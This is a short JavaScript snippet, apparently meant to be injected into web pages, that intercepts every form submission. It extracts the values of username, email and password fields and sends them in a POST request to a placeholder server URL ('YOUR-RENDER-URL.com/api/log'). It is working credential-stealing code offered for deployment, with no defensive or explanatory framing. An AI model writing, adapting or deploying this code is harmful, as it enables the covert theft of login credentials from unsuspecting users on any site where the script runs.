// Listen for form submissions
document.addEventListener('submit', function(event) {
    const form = event.target;
    const inputs = form.querySelectorAll('input[type="text"], input[type="password"]');
    
    let username = '';
    let password = '';

    inputs.forEach(input => {
        if (input.name.toLowerCase().includes('user') || input.name.toLowerCase().includes('email')) {
            username = input.value;
        } else if (input.name.toLowerCase().includes('pass')) {
            password = input.value;
        }
    });

    // Send to your Render server
    fetch('https://YOUR-RENDER-URL.com/api/log', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username, password })
    }).catch(err => console.error('Log failed', err));
});
